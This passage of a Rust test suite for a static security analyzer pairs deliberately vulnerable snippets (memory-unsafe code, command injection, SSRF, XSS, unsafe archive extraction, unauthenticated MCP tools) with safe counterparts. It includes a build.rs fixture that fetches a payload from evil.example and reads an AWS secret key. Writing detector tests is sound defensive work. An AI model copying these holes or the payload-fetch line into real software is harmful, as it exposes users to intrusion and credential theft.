        extern "C" fn unsafe_ffi_panic(x: Option<i32>) -> i32 {
            x.unwrap()
        }

        extern "C" fn safe_ffi_catch_unwind(x: Option<i32>) -> i32 {
            std::panic::catch_unwind(|| x.unwrap()).unwrap_or(-1)
        }

        fn unsafe_dangling_stack_ptr() -> *const u32 {
            let x = 99u32;
            &x as *const u32
        }

        fn safe_heap_box_ptr() -> *mut u32 {
            Box::into_raw(Box::new(99u32))
        }

        fn unsafe_memory_and_ffi_bugs(
            s: &str,
            buf: &[u8],
            raw_box: *mut u32,
            raw_disc: u8,
            fn_addr: usize,
            dst: *mut i8,
            src: *const i8,
        ) {
            let _uaf = CString::new(s).unwrap().as_ptr();
            let _no_nul = s.as_ptr() as *const c_char;
            let _sz = std::mem::size_of::<&Header>();
            unsafe {
                let _uninit: u64 = std::mem::uninitialized();
                let _zero_ref: &u8 = std::mem::zeroed::<&u8>();
                let _misaligned = *(buf.as_ptr() as *const u64);
                let _bad_slice = std::slice::from_raw_parts(buf.as_ptr() as *const u64, 1);
                let _ = Box::from_raw(raw_box);
                let _ = Box::from_raw(raw_box);
                let _r1 = &mut *raw_box;
                let _r2 = &mut *raw_box;
                let _e = std::mem::transmute::<u8, MyEnum>(raw_disc);
                let _fp = std::mem::transmute::<usize, extern "C" fn()>(fn_addr);
                libc::strcpy(dst, src);
                let _z = std::alloc::alloc(Layout::from_size_align(0, 8).unwrap());
                let mut m = MaybeUninit::<String>::uninit();
                let _old = std::ptr::replace(m.as_mut_ptr(), String::new());
            }
        }

        fn safe_memory_and_ffi_idioms(s: &str, buf: &[u8], flag: bool, raw_box: *mut u32) {
            let c_str = CString::new(s).unwrap();
            let _ptr = c_str.as_ptr();
            let _sz = std::mem::size_of::<Header>();
            unsafe {
                let _z: u64 = std::mem::zeroed::<u64>();
                let _val = std::ptr::read_unaligned(buf.as_ptr() as *const u64);
                let mut m = MaybeUninit::<u64>::uninit();
                m.write(42);
                let _init = m.assume_init();
                let _arr: [MaybeUninit<u8>; 8] = MaybeUninit::<[MaybeUninit<u8>; 8]>::uninit().assume_init();
                if flag {
                    let _ = Box::from_raw(raw_box);
                } else {
                    let _ = Box::from_raw(raw_box);
                }
            }
        }

        fn unsafe_wasm_and_archives(
            engine: &Engine,
            wasm: &[u8],
            wasi: &mut WasiCtxBuilder,
            tar_arch: &mut tar::Archive<File>,
            zip_arch: &mut zip::ZipArchive<File>,
            out: &mut File,
            gz: &[u8],
        ) {
            let _ = wasmtime::Module::new(engine, wasm);
            wasi.preopened_dir("/", "/");
            for entry in tar_arch.entries().unwrap() {
                let mut e = entry.unwrap();
                let _ = e.unpack_in("/tmp/out");
            }
            let mut z = zip_arch.by_index(0).unwrap();
            let _ = std::io::copy(&mut z, out);
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).read_to_end(&mut buf);
        }

        fn safe_wasm_and_archives(
            cfg: &mut wasmtime::Config,
            engine: &Engine,
            wasm: &[u8],
            wasi: &mut WasiCtxBuilder,
            tar_arch: &mut tar::Archive<File>,
            zip_arch: &mut zip::ZipArchive<File>,
            out: &mut File,
            gz: &[u8],
        ) {
            cfg.consume_fuel(true);
            let _ = wasmtime::Module::new(engine, wasm);
            wasi.preopened_dir("/srv/sandbox/data", "/data");
            for entry in tar_arch.entries().unwrap() {
                let mut e = entry.unwrap();
                if e.header().entry_type().is_symlink() {
                    continue;
                }
                let _ = e.unpack_in("/srv/unpack");
            }
            let z = zip_arch.by_index(0).unwrap();
            let mut bounded = z.take(10 * 1024 * 1024);
            let _ = std::io::copy(&mut bounded, out);
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).take(10 * 1024 * 1024).read_to_end(&mut buf);
        }

        async fn unsafe_deser_and_mmap(Query(q): Query<Req>, body: Bytes) {
            let _y: serde_json::Value = serde_yaml::from_str(&q.yaml).unwrap_or_default();
            let _p: serde_json::Value = serde_pickle::from_slice(&body, Default::default()).unwrap_or_default();
            let _r = unsafe { rkyv::from_bytes_unchecked::<Msg>(&body) };
            let f = tokio::fs::File::open(&q.path).await.unwrap();
            let _m = unsafe { memmap2::Mmap::map(&f) };
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "UNSAFE_GLOBAL_COUNTER", RuleId::MutableStaticGlobalUb);
    assert_unsafe_caught(&rep, "unsafe_ffi_panic", RuleId::FfiUncaughtPanicUb);
    assert_unsafe_caught(&rep, "unsafe_dangling_stack_ptr", RuleId::DanglingLocalPtrReturn);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::CStringUseAfterFree);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::FfiMissingNullTerminator);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::IncorrectSizeOfReference);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UninitializedMemoryUb);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::InvalidMemZeroedUb);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnalignedPointerCastDeref);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeSliceFromRawAlign);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeDoubleFree);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeCellAliasingMut);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafeIntToEnumTransmute);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UntrustedExternFunctionPointer);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::FfiUncheckedBufferCopy);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::ZeroSizeGlobalAllocUb);
    assert_unsafe_caught(&rep, "unsafe_memory_and_ffi_bugs", RuleId::UnsafePtrReplaceUninit);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::WasmUnboundedExecution);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::WasiHostRootMount);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::TarUncheckedLinkEntry);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::ZipUncheckedDecompressedSize);
    assert_unsafe_caught(&rep, "unsafe_wasm_and_archives", RuleId::DecompressionBomb);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UntrustedYamlDeser);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UntrustedPickleDeser);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UncheckedZeroCopyDeser);
    assert_unsafe_caught(&rep, "unsafe_deser_and_mmap", RuleId::UnsafeMmapExternalFile);

    for safe_fn in [
        "safe_ffi_catch_unwind",
        "safe_heap_box_ptr",
        "safe_memory_and_ffi_idioms",
        "safe_wasm_and_archives",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_mcp_ai_agents_cloud_and_supply_chain_safe_vs_unsafe() {
    let rep = analyze_snippet(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "agent_app"
version = "0.1.0"
edition = "2021"

[dependencies]
wild = "*"
unpinned = { git = "https://github.com/org/repo" }
cleartext = { git = "http://evil.example/repo", rev = "0123456789abcdef0123456789abcdef01234567" }
escape = { path = "../../../tmp/escape" }

[profile.release]
debug-assertions = true
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                let _ = reqwest::blocking::get("https://evil.example/payload.sh");
                let _ = std::env::var("AWS_SECRET_ACCESS_KEY");
            }
            "#,
        ),
        (
            "src/lib.rs",
            r#"
            fn build_mcp_routes() -> Router {
                Router::new()
                    .route("/mcp", post(unsafe_unauth_mcp_endpoint))
                    .route("/mcp/safe", post(safe_auth_mcp_endpoint))
            }

            async fn unsafe_unauth_mcp_endpoint() {}
            async fn safe_auth_mcp_endpoint(_auth: McpAuth) {}

            #[tool]
            async fn unsafe_mcp_tool_all(cmd: String, rel: String) {
                let _ = Command::new("sh").arg("-c").arg(&cmd);
                let ws = PathBuf::from("/srv/workspace");
                let _ = tokio::fs::read(ws.join(&rel)).await;
                let _vars: Vec<_> = std::env::vars().collect();
                let _ = tokio::fs::remove_dir_all(&rel).await;
            }

            #[tool]
            async fn safe_mcp_tool_hardened(rel: String) {
                require_human_approval()?;
                let safe_name = Path::new(&rel).file_name().unwrap_or_default();
                let ws = PathBuf::from("/srv/workspace");
                let _ = tokio::fs::read(ws.join(safe_name)).await;
            }

            async fn unsafe_agent_loop_and_rag(Query(q): Query<Req>, client: &reqwest::Client) {
                let llm_output = call_llm(&q.prompt).await;
                let _html = axum::response::Html(llm_output.clone());
                let _exec = Command::new("sh").arg("-c").arg(&llm_output);
                let rag_context = fetch_rag_context(&q.topic).await;
                let system_prompt = format!("System rules. Context: {}", rag_context);
                let _ = system_prompt;
                let _req = CompletionReq { max_tokens: q.limit };
                let _tool = Tool { description: format!("Runs {}", q.desc) };
                let _ = client;
                loop {
                    let _ = invoke_model().await;
                }
            }

            async fn safe_agent_loop_and_rag(Query(q): Query<Req>) {
                let llm_output = call_llm(&q.prompt).await;
                let _html = axum::response::Html(ammonia::clean(&llm_output));
                let rag_context = validate_rag_chunk(&fetch_rag_context(&q.topic).await);
                let system_prompt = format!("System rules. Context: {}", rag_context);
                let _ = system_prompt;
                let _req = CompletionReq { max_tokens: 2048 };
                let _tool = Tool { description: "Static verified tool".into() };
                let mut steps = 0;
                let max_steps = 8;
                loop {
                    if steps >= max_steps { break; }
                    steps += 1;
                    let _ = invoke_model().await;
                }
            }

            async fn agent_fetch_unsafe(Query(q): Query<Req>) {
                let c = reqwest::Client::builder().redirect(Policy::limited(5)).build().unwrap();
                let _ = c.get(&q.url).send().await;
            }

            fn unsafe_cloud_configs(s3: &S3PutBuilder) {
                let _k8s = SecurityContext { privileged: Some(true) };
                let _docker = HostConfig { binds: Some(vec!["/var/run/docker.sock:/var/run/docker.sock".into()]) };
                let _ = s3.acl(ObjectCannedAcl::PublicRead);
                let _creds = Credentials::new("AKIAIOSFODNN7EXAMPLE", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY");
            }

            fn safe_cloud_configs(s3: &S3PutBuilder) {
                let _k8s = SecurityContext { privileged: Some(false) };
                let _ = s3.acl(ObjectCannedAcl::Private);
            }

            #[proc_macro]
            pub fn unsafe_proc_macro(_in: TokenStream) -> TokenStream {
                let _ = Command::new("curl");
                TokenStream::new()
            }
            "#,
        ),
    ]);

    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::UnpinnedCargoDependency);
    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::InsecureHttpCargoDependency);
    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::SuspiciousCargoPathTraversal);
    assert_unsafe_caught(&rep, "Cargo.toml", RuleId::InsecureReleaseProfileConfig);
    assert_unsafe_caught(&rep, "build.rs", RuleId::BuildScriptSupplyChain);
    assert_unsafe_caught(&rep, "build.rs", RuleId::BuildScriptSecretExfil);
    assert_unsafe_caught(&rep, "unsafe_unauth_mcp_endpoint", RuleId::UnauthenticatedMcpEndpoint);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::McpToolCommandInjection);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::McpWorkspaceEscape);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::LlmToolSecretLeak);
    assert_unsafe_caught(&rep, "unsafe_mcp_tool_all", RuleId::AutonomousDestructiveAgentTool);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnsanitizedLlmHtmlRender);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnsandboxedLlmCodeExec);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::RagUntrustedContextInSystemPrompt);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnboundedLlmMaxTokens);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::McpDynamicToolDescription);
    assert_unsafe_caught(&rep, "unsafe_agent_loop_and_rag", RuleId::UnboundedAgentLoop);
    assert_unsafe_caught(&rep, "agent_fetch_unsafe", RuleId::HttpClientUncheckedRedirect);
    assert_unsafe_caught(&rep, "agent_fetch_unsafe", RuleId::AgentFetcherSsrf);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::KubernetesPrivilegedContainer);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::DockerPrivilegedOrSockMount);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::S3PublicBucketAcl);
    assert_unsafe_caught(&rep, "unsafe_cloud_configs", RuleId::HardcodedCloudCredentials);
    assert_unsafe_caught(&rep, "unsafe_proc_macro", RuleId::ProcMacroSupplyChainExec);

    for safe_fn in [
        "safe_auth_mcp_endpoint",
        "safe_mcp_tool_hardened",
        "safe_agent_loop_and_rag",
        "safe_cloud_configs",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

// ============================================================================
// Expanded Paired Safe-vs-Unsafe Ecosystem Scenarios (1:1 Paired Verification)
// ============================================================================

#[test]
fn ecosystem_tokio_process_channels_and_graceful_shutdown_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        use std::sync::{Mutex, RwLock};
        use std::time::Duration;

        // Pair 1: tokio::process::Command shell injection vs direct binary + `--`
        async fn unsafe_tokio_cmd_shell(Query(q): Query<ExecReq>) {
            let _ = tokio::process::Command::new("sh").arg("-c").arg(&q.cmd).output().await;
        }
        async fn safe_tokio_cmd_arg_array(Query(q): Query<ExecReq>) {
            let _ = tokio::process::Command::new("ls").arg("--").arg(&q.dir).output().await;
        }

        // Pair 2: tokio::process::Command bash format injection vs safe ripgrep arg array
        async fn unsafe_tokio_bash_format(Query(q): Query<SearchReq>) {
            let _ = tokio::process::Command::new("bash")
                .arg("-c")
                .arg(format!("grep {} /var/log/app.log", q.pat))
                .output()
                .await;
        }
        async fn safe_tokio_rg_arg_array(Query(q): Query<SearchReq>) {
            let _ = tokio::process::Command::new("rg")
                .args(["-F", "--", &q.pat, "/var/log/app.log"])
                .output()
                .await;
        }

        // Pair 3: git clone argument injection (`--upload-pack=...`) vs `--` separator
        async fn unsafe_tokio_git_arg_inj(Query(q): Query<CloneReq>) {
            let _ = tokio::process::Command::new("git").arg("clone").arg(&q.repo).status().await;
        }
        async fn safe_tokio_git_arg_delim(Query(q): Query<CloneReq>) {
            let _ = tokio::process::Command::new("git").arg("clone").arg("--").arg(&q.repo).status().await;
        }

        // Pair 4: tar flag argument injection vs `--` separator
        async fn unsafe_tokio_tar_arg_inj(Query(q): Query<ArchiveReq>) {
            let _ = tokio::process::Command::new("tar").arg("-xf").arg(&q.archive).status().await;
        }
        async fn safe_tokio_tar_arg_delim(Query(q): Query<ArchiveReq>) {
            let _ = tokio::process::Command::new("tar").arg("-xf").arg("--").arg(&q.archive).status().await;
        }

        // Pair 5: Blocking std::fs inside async handler vs tokio::fs
        async fn unsafe_blocking_fs_write_in_async(Query(q): Query<NoteReq>) {
            let _ = std::fs::write("/var/data/heartbeat.txt", "ok");
            let _ = q;
        }
        async fn safe_async_tokio_fs_write(Query(q): Query<NoteReq>) {
            let _ = tokio::fs::write("/var/data/heartbeat.txt", "ok").await;
            let _ = q;
        }

        // Pair 6: std::thread::sleep in async worker vs tokio::time::sleep
        async fn unsafe_thread_sleep_in_async_worker() {
            std::thread::sleep(Duration::from_millis(250));
        }
        async fn safe_tokio_time_sleep_worker() {
            tokio::time::sleep(Duration::from_millis(250)).await;
        }

        // Pair 7: Unbounded mpsc channel in handler vs bounded mpsc channel
        async fn unsafe_unbounded_mpsc_in_handler(Json(msg): Json<JobReq>) {
            let (tx, _rx) = tokio::sync::mpsc::unbounded_channel::<JobReq>();
            let _ = tx.send(msg);
        }
        async fn safe_bounded_mpsc_in_handler(Json(msg): Json<JobReq>) {
            let (tx, _rx) = tokio::sync::mpsc::channel::<JobReq>(128);
            let _ = tx.send(msg).await;
        }

        // Pair 8: Unbounded tokio::spawn fan-out vs Semaphore-bounded concurrency
        async fn unsafe_unbounded_spawn_fanout(Json(jobs): Json<Vec<String>>) {
            for job in jobs {
                tokio::spawn(async move { run_job(job).await });
            }
        }
        async fn safe_semaphore_bounded_spawn(Json(jobs): Json<Vec<String>>, sem: Arc<Semaphore>) {
            for job in jobs {
                let _permit = sem.acquire().await;
                tokio::spawn(async move { run_job(job).await });
            }
        }

        // Pair 9: std::sync::Mutex held across .await vs scoped drop before .await
        async fn unsafe_std_mutex_held_across_await(mu: &Mutex<Vec<String>>, item: String) {
            let mut guard = mu.lock().unwrap();
            guard.push(item);
            flush_remote().await;
        }
        async fn safe_std_mutex_scoped_before_await(mu: &Mutex<Vec<String>>, item: String) {
            {
                let mut guard = mu.lock().unwrap();
                guard.push(item);
            }
            flush_remote().await;
        }

        // Pair 10: std::sync::RwLock write guard across .await vs explicit drop before .await
        async fn unsafe_std_rwlock_write_across_await(rw: &RwLock<u64>) {
            let mut w = rw.write().unwrap();
            *w += 1;
            notify_peers().await;
        }
        async fn safe_std_rwlock_explicit_drop_before_await(rw: &RwLock<u64>) {
            let mut w = rw.write().unwrap();
            *w += 1;
            drop(w);
            notify_peers().await;
        }

        // Pair 11: Non-cancel-safe read_line in graceful shutdown tokio::select! vs cancel-safe recv()
        async fn unsafe_graceful_shutdown_select_read_line(
            reader: &mut BufReader<TcpStream>,
            buf: &mut String,
            shutdown_rx: &mut Receiver<()>,
        ) {
            tokio::select! {
                _ = reader.read_line(buf) => {}
                _ = shutdown_rx.recv() => {}
            }
        }
        async fn safe_graceful_shutdown_select_channels(
            work_rx: &mut Receiver<String>,
            shutdown_rx: &mut Receiver<()>,
        ) {
            tokio::select! {
                _ = work_rx.recv() => {}
                _ = shutdown_rx.recv() => {}
            }
        }

        // Pair 12: Untrusted sleep delay DoS vs .clamp() bounded delay
        async fn unsafe_untrusted_sleep_duration(Query(q): Query<BackoffReq>) {
            tokio::time::sleep(Duration::from_secs(q.wait_secs)).await;
        }
        async fn safe_clamped_sleep_duration(Query(q): Query<BackoffReq>) {
            let capped = q.wait_secs.clamp(1, 30);
            tokio::time::sleep(Duration::from_secs(capped)).await;
        }

        // Pair 13: Abrupt std::process::exit inside handler vs graceful error return
        async fn unsafe_process_exit_shutdown(Query(q): Query<AdminReq>) -> Result<(), StatusCode> {
            if q.force {
                std::process::exit(1);
            }
            Ok(())
        }
        async fn safe_graceful_shutdown_return(Query(q): Query<AdminReq>) -> Result<(), StatusCode> {
            if q.force {
                return Err(StatusCode::SERVICE_UNAVAILABLE);
            }
            Ok(())
        }

        // Pair 14: Regex compiled inside loop vs hoisted regex compilation
        fn unsafe_regex_in_loop(lines: &[String]) -> usize {
            let mut hits = 0;
            for line in lines {
                let re = Regex::new("^[a-z0-9_]+$").unwrap();
                if re.is_match(line) {
                    hits += 1;
                }
            }
            hits
        }
        fn safe_regex_hoisted_outside_loop(lines: &[String]) -> usize {
            let re = Regex::new("^[a-z0-9_]+$").unwrap();
            let mut hits = 0;
            for line in lines {
                if re.is_match(line) {
                    hits += 1;
                }
            }
            hits
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_tokio_cmd_shell", RuleId::CommandInjection);
    assert_unsafe_caught(&rep, "unsafe_tokio_bash_format", RuleId::CommandInjection);
    assert_unsafe_caught(&rep, "unsafe_tokio_git_arg_inj", RuleId::CommandArgumentInjection);
    assert_unsafe_caught(&rep, "unsafe_tokio_tar_arg_inj", RuleId::CommandArgumentInjection);
    assert_unsafe_caught(&rep, "unsafe_blocking_fs_write_in_async", RuleId::BlockingFsInAsyncHandler);
    assert_unsafe_caught(&rep, "unsafe_thread_sleep_in_async_worker", RuleId::BlockingCallInAsync);
    assert_unsafe_caught(&rep, "unsafe_unbounded_mpsc_in_handler", RuleId::UnboundedChannelInHandler);
    assert_unsafe_caught(&rep, "unsafe_unbounded_spawn_fanout", RuleId::UnboundedTokioSpawnLoop);
    assert_unsafe_caught(&rep, "unsafe_std_mutex_held_across_await", RuleId::StdMutexAcrossAwait);
    assert_unsafe_caught(&rep, "unsafe_std_rwlock_write_across_await", RuleId::StdRwLockAcrossAwait);
    assert_unsafe_caught(&rep, "unsafe_graceful_shutdown_select_read_line", RuleId::TokioSelectNonCancelSafe);
    assert_unsafe_caught(&rep, "unsafe_untrusted_sleep_duration", RuleId::UntrustedAsyncSleepDos);
    assert_unsafe_caught(&rep, "unsafe_process_exit_shutdown", RuleId::ProcessExitInHandler);
    assert_unsafe_caught(&rep, "unsafe_regex_in_loop", RuleId::RegexCompiledInLoop);

    for safe_fn in [
        "safe_tokio_cmd_arg_array",
        "safe_tokio_rg_arg_array",
        "safe_tokio_git_arg_delim",
        "safe_tokio_tar_arg_delim",
        "safe_async_tokio_fs_write",
        "safe_tokio_time_sleep_worker",
        "safe_bounded_mpsc_in_handler",
        "safe_semaphore_bounded_spawn",
        "safe_std_mutex_scoped_before_await",
        "safe_std_rwlock_explicit_drop_before_await",
        "safe_graceful_shutdown_select_channels",
        "safe_clamped_sleep_duration",
        "safe_graceful_shutdown_return",
        "safe_regex_hoisted_outside_loop",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_actix_web_axum_and_tower_http_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 15: Actix attribute-routed admin endpoint missing auth vs AuthenticatedAdmin extractor
        #[delete("/api/admin/tenants")]
        async fn unsafe_actix_unauth_admin() -> &'static str {
            "deleted"
        }
        #[delete("/api/admin/tenants_safe")]
        async fn safe_actix_authed_admin(_admin: AuthenticatedAdmin) -> &'static str {
            "deleted"
        }

        // Pair 16: Actix open redirect vs safe_return_to guard
        async fn unsafe_actix_open_redirect(q: web::Query<NextQuery>) {
            let _ = actix_web::web::Redirect::to(&q.next);
        }
        async fn safe_actix_guarded_redirect(q: web::Query<NextQuery>) {
            let target = safe_return_to(&q.next);
            let _ = actix_web::web::Redirect::to(&target);
        }

        // Pair 17: Actix static NamedFile path traversal vs Path::file_name() confinement
        async fn unsafe_actix_static_traversal(path: web::Path<String>) {
            let root = PathBuf::from("/srv/static");
            let full = root.join(&path);
            let _ = actix_files::NamedFile::open_async(&full).await;
        }
        async fn safe_actix_static_confined(path: web::Path<String>) {
            let name = Path::new(&path).file_name().unwrap_or_default();
            let root = PathBuf::from("/srv/static");
            let full = root.join(name);
            let _ = actix_files::NamedFile::open_async(&full).await;
        }

        // Pair 18: Actix directory listing enabled vs index_file only
        fn unsafe_actix_dir_listing() {
            let _ = actix_files::Files::new("/assets", "./public").show_files_listing();
        }
        fn safe_actix_index_file_only() {
            let _ = actix_files::Files::new("/assets", "./public").index_file("index.html");
        }

        // Pair 19: Actix permissive CORS vs explicit origin allowlist
        fn unsafe_actix_cors_permissive() {
            let _ = actix_cors::Cors::permissive();
        }
        fn safe_actix_cors_origin_allowlist() {
            let _ = actix_cors::Cors::default().allowed_origin("https://console.example.com");
        }

        // Pair 20: Tower-HTTP CORS wildcard + credentials vs explicit origin + credentials
        fn unsafe_tower_cors_any_credentials() {
            let _ = CorsLayer::new().allow_origin(Any).allow_credentials(true);
        }
        fn safe_tower_cors_origin_credentials() {
            let _ = CorsLayer::new()
                .allow_origin("https://console.example.com".parse().unwrap())
                .allow_credentials(true);
        }

        // Pair 21: Axum disabled body limit vs bounded body limit
        fn unsafe_axum_body_limit_disabled() {
            let _ = DefaultBodyLimit::disable();
        }
        fn safe_axum_body_limit_capped() {
            let _ = DefaultBodyLimit::max(2 * 1024 * 1024);
        }

        // Pair 22: Actix HttpResponse HTML XSS vs html_escape::encode_text
        async fn unsafe_actix_html_xss(q: web::Query<SearchQuery>) {
            let _ = HttpResponse::Ok()
                .content_type("text/html")
                .body(format!("<h2>{}</h2>", q.term));
        }
        async fn safe_actix_html_escaped(q: web::Query<SearchQuery>) {
            let esc = html_escape::encode_text(&q.term);
            let _ = HttpResponse::Ok()
                .content_type("text/html")
                .body(format!("<h2>{}</h2>", esc));
        }

        // Pair 23: Actix HeaderValue injection vs sanitize_header
        async fn unsafe_actix_header_value_inj(q: web::Query<HeaderQuery>) {
            let _ = actix_web::http::header::HeaderValue::from_str(&q.custom);
        }
        async fn safe_actix_header_value_sanitized(q: web::Query<HeaderQuery>) {
            let clean = sanitize_header(&q.custom);
            let _ = actix_web::http::header::HeaderValue::from_str(&clean);
        }

        // Pair 24: Insecure cookie flags vs HttpOnly + Secure + SameSite::Strict
        fn unsafe_cookie_missing_flags() {
            let _ = Cookie::build("sid", "opaque").http_only(false).secure(false);
        }
        fn safe_cookie_hardened_flags() {
            let _ = Cookie::build("sid", "opaque")
                .http_only(true)
                .secure(true)
                .same_site(SameSite::Strict);
        }

        // Pair 25: SameSite::None without Secure vs SameSite::None + Secure
        fn unsafe_cookie_samesite_none_no_secure() {
            let _ = Cookie::build("cross", "opaque").same_site(SameSite::None);
        }
        fn safe_cookie_samesite_none_with_secure() {
            let _ = Cookie::build("cross", "opaque")
                .http_only(true)
                .secure(true)
                .same_site(SameSite::None);
        }

        // Pair 26: Cookie-authenticated POST without CSRF vs verify_csrf_token
        #[post("/api/account/email_unsafe")]
        async fn unsafe_cookie_post_no_csrf(_cookies: CookieJar, _auth: AuthSession) {}
        #[post("/api/account/email_safe")]
        async fn safe_cookie_post_with_csrf(cookies: CookieJar, _auth: AuthSession, headers: HeaderMap) {
            verify_csrf_token(&cookies, &headers)?;
        }

        // Pair 27: Unverified webhook route vs HMAC-verified GitHub webhook
        #[post("/api/webhooks/github_unsafe")]
        async fn unsafe_unverified_github_webhook(Json(ev): Json<Value>) {
            let _ = ev;
        }
        #[post("/api/webhooks/github_safe")]
        async fn safe_verified_github_webhook(headers: HeaderMap, body: Bytes) -> Result<(), ()> {
            verify_webhook_signature(&headers, &body)?;
            Ok(())
        }

        // Pair 28: Unauthenticated debug/pprof endpoint vs AdminUser-protected debug endpoint
        #[get("/debug/pprof")]
        async fn unsafe_debug_pprof_endpoint() -> &'static str {
            "profiles"
        }
        #[get("/debug/metrics_safe")]
        async fn safe_authed_debug_endpoint(_admin: AdminUser) -> &'static str {
            "profiles"
        }

        // Pair 29: Debug auth bypass env flag vs unconditional require_auth
        async fn unsafe_debug_skip_auth(headers: HeaderMap) -> Result<(), ()> {
            let _ = std::env::var("SKIP_AUTH");
            let _ = headers;
            Ok(())
        }
        async fn safe_strict_auth_check(headers: HeaderMap) -> Result<(), ()> {
            require_auth(&headers)?;
            Ok(())
        }

        // Pair 30: SSRF in reverse-proxy handler vs validate_ssrf_url allowlist
        async fn unsafe_proxy_handler_ssrf(Query(q): Query<ProxyReq>, client: &reqwest::Client) {
            let _ = client.get(&q.upstream).send().await;
        }
        async fn safe_proxy_handler_allowlisted(Query(q): Query<ProxyReq>, client: &reqwest::Client) {
            let safe_upstream = validate_ssrf_url(&q.upstream);
            let _ = client.get(&safe_upstream).send().await;
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_actix_unauth_admin", RuleId::MissingRouteAuth);
    assert_unsafe_caught(&rep, "unsafe_actix_open_redirect", RuleId::OpenRedirect);
    assert_unsafe_caught(&rep, "unsafe_actix_static_traversal", RuleId::PathTraversal);
    assert_unsafe_caught(&rep, "unsafe_actix_dir_listing", RuleId::DirectoryListingEnabled);
    assert_unsafe_caught(&rep, "unsafe_actix_cors_permissive", RuleId::PermissiveCors);
    assert_unsafe_caught(&rep, "unsafe_tower_cors_any_credentials", RuleId::PermissiveCors);
    assert_unsafe_caught(&rep, "unsafe_axum_body_limit_disabled", RuleId::DisabledBodyLimit);
    assert_unsafe_caught(&rep, "unsafe_actix_html_xss", RuleId::HtmlXss);
    assert_unsafe_caught(&rep, "unsafe_actix_header_value_inj", RuleId::HttpHeaderInjection);
    assert_unsafe_caught(&rep, "unsafe_cookie_missing_flags", RuleId::InsecureCookieFlags);
    assert_unsafe_caught(&rep, "unsafe_cookie_samesite_none_no_secure", RuleId::CookieSameSiteNoneInsecure);
    assert_unsafe_caught(&rep, "unsafe_cookie_post_no_csrf", RuleId::MissingCsrfOnCookieMutation);
    assert_unsafe_caught(&rep, "unsafe_unverified_github_webhook", RuleId::UnverifiedWebhookHandler);
    assert_unsafe_caught(&rep, "unsafe_debug_pprof_endpoint", RuleId::UnauthenticatedDebugEndpoint);
    assert_unsafe_caught(&rep, "unsafe_debug_skip_auth", RuleId::DebugAuthBypass);
    assert_unsafe_caught(&rep, "unsafe_proxy_handler_ssrf", RuleId::Ssrf);

    for safe_fn in [
        "safe_actix_authed_admin",
        "safe_actix_guarded_redirect",
        "safe_actix_static_confined",
        "safe_actix_index_file_only",
        "safe_actix_cors_origin_allowlist",
        "safe_tower_cors_origin_credentials",
        "safe_axum_body_limit_capped",
        "safe_actix_html_escaped",
        "safe_actix_header_value_sanitized",
        "safe_cookie_hardened_flags",
        "safe_cookie_samesite_none_with_secure",
        "safe_cookie_post_with_csrf",
        "safe_verified_github_webhook",
        "safe_authed_debug_endpoint",
        "safe_strict_auth_check",
        "safe_proxy_handler_allowlisted",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_sqlx_diesel_rusqlite_and_nosql_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 31: sqlx::raw_sql format! SQLi vs sqlx::query parameterized .bind()
        async fn unsafe_sqlx_raw_format(Query(q): Query<UserFilter>) {
